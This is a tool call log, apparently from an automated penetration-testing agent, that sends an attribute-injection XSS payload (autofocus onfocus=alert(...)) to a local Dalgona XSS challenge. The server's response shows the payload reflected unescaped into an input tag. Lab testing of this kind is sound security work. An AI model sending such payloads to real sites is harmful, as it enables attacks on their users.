# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: try_attr_injection_onfocus
- **Call ID**: 3KYKIWnHOrGG66sMo8tuY0oFT2v

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=test" autofocus onfocus=alert(String.fromCharCode(88,83,83))
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32800/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32800/page)
[info] request packet (256 bytes):
GET /page?name=test%22+autofocus+onfocus%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29 HTTP/1.1
Host: 127.0.0.1:32800
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32800 is open
[info] dns: 90ns, connect: 213.066µs, server: 2.220741952s, total: 2.222091052s
[info] response: HTTP/1.0 200 OK (body size: 1060)
[info] response packet [size:1216] saved to /home/djx/yakit-projects/temp/http-response-395794563.txt
[info] response packet (1216 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 08 Dec 2026 14:29:43 GMT
Content-Length: 1060


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss10.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="test" autofocus onfocus=alert(String.fromCharCode(88,83,83))">
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
